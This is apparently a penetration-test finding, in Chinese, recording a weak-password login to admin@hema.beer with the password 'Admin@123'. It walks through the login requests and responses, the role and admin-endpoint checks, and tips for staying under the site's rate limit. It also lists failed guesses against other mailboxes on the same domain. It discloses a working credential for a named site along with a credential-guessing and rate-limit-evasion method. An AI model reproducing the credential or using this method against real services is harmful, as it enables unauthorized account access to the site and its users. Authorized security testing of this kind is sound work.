# hema.beer admin@hema.beer 弱口令命中（Admin@123，role=user 无特权）

## 前置条件
- 目标暴露 POST /api/v1/auth/login（JSON，email+password）。
- login 限速紧：请求间隔 ≥8s，避免触发风控。
- 候选集：优先「账号词@123」「域词@年份」「支付商户关键词」模式，非字典穷举（13 条精选内命中）。

## 复现步骤（四步判别）

1) 先验证 login oracle 正常（非正确凭据不通过）：
```
POST /api/v1/auth/login {"email":"admin@hema.beer","password":"wrongpass"}
→ 401 {"code":401,"message":"invalid email or password"}
```

2) 弱凭据命中：
```
POST /api/v1/auth/login {"email":"admin@hema.beer","password":"Admin@123"}
→ 200 {"code":0,"data":{"access_token":"eyJ...","user_id":332,...}}
```

3) 角色判别：
```
GET /api/v1/auth/me  (Authorization: Bearer <token>)
→ 200 {"id":332,"role":"user","balance":0,"created_at":"2026-10-30T16:28:15Z",...}
```

4) 管理员面判别：
```
GET /api/v1/admin/channels  (Authorization: Bearer <token>)
→ 403 {"code":"FORBIDDEN","message":"Admin access required"}
```

## 判据
- 三步判别：200 登录 + /auth/me role=admin + /admin/* 200 才算管理员接管；
  本例 role=user、balance=0、/admin/* 403 ⇒ 只是"名叫 admin"的普通账号，无特权收益，弱口令存在但目标未达成。

## 对照（同法可用于其它前缀邮箱）
- root@hema.beer 20 条候选、hema@hema.beer 14 条候选全部 401（含 X@123、域派生、支付商户关键词派生），仅 admin@ 命中。

## 失败常见原因
- 代理/出口坏代理导致请求失败：unset 坏代理后直连成功。
- 请求过快触发限速：间隔 <8s 会被拒。
- 误把 role=user 的命中当接管：必须走完 /auth/me + /admin/* 判别再下结论。

## 证伪条件
若该账号在其它上下文（面板特殊路由/组权限）有特权行为，则「无特权」判定不成立——实测 admin API 403。